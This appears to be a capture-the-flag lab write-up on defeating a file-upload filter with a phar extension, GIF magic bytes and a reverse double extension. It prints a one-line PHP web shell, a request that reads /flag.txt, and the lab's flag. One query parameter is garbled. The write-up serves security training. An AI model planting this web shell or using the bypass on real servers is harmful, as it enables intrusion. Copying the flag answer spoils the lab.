---
order: 7
---


We have one question in this section

![[Pasted image 20261214000600.png]]

I tried to upload file.php but, got that php extension is blacklisted so, I substitute it with <span style="color: red; font-weight:bold;">phar</span>, this time got  

```
Only images allowed
```

you can FUZZ content type to see which extensions are whitelisted, we identified that these extensions are whitelisted (<span style="color: red; font-weight:bold;">jpg, gif, png, jpeg</span>) 

now, I want to use trick for whitelisting, I waste much time using double extension technique like this 

![[Screenshot_2026-12-13_13_05_15.png]]

file uploaded successfully, now I want to include my web-shell code to file's content

```php
<?php system($_REQUEST['cmd']); ?>
```

![[Screenshot_2026-12-13_13_07_32.png]]

We encountered this error again, but this time for another reason it's for <span style="color: red; font-weight:bold;">mime type</span> 

I tried to bypass this via start with the magic bytes for <span style="color: red; font-weight:bold;">jpg, gif, png, jpeg</span> and the won worked was <span style="color: red; font-weight:bold;">gif</span> 

![[Screenshot_2026-12-13_13_16_44.png]]

then I tried to visit the file path, but still the server handles it as image and just disclose the content not execute it.

after some times, I tried to use reverse double extension like <span style="color: red; font-weight:bold;">troll.jpg.phar</span> and upload 

![[Screenshot_2026-12-13_16_37_21.png]]

then, try to access it via through this url  

```url
GET /profile_images/troll.jpg.phar?cةي=cat%20/flag.txt HTTP/1.1
```

![[Screenshot_2026-12-13_16_37_08.png]]

the answer is: <span style="color:yellow; font-size:20px;">HTB{m461c4l_c0n73n7_3xpl0174710n}</span> 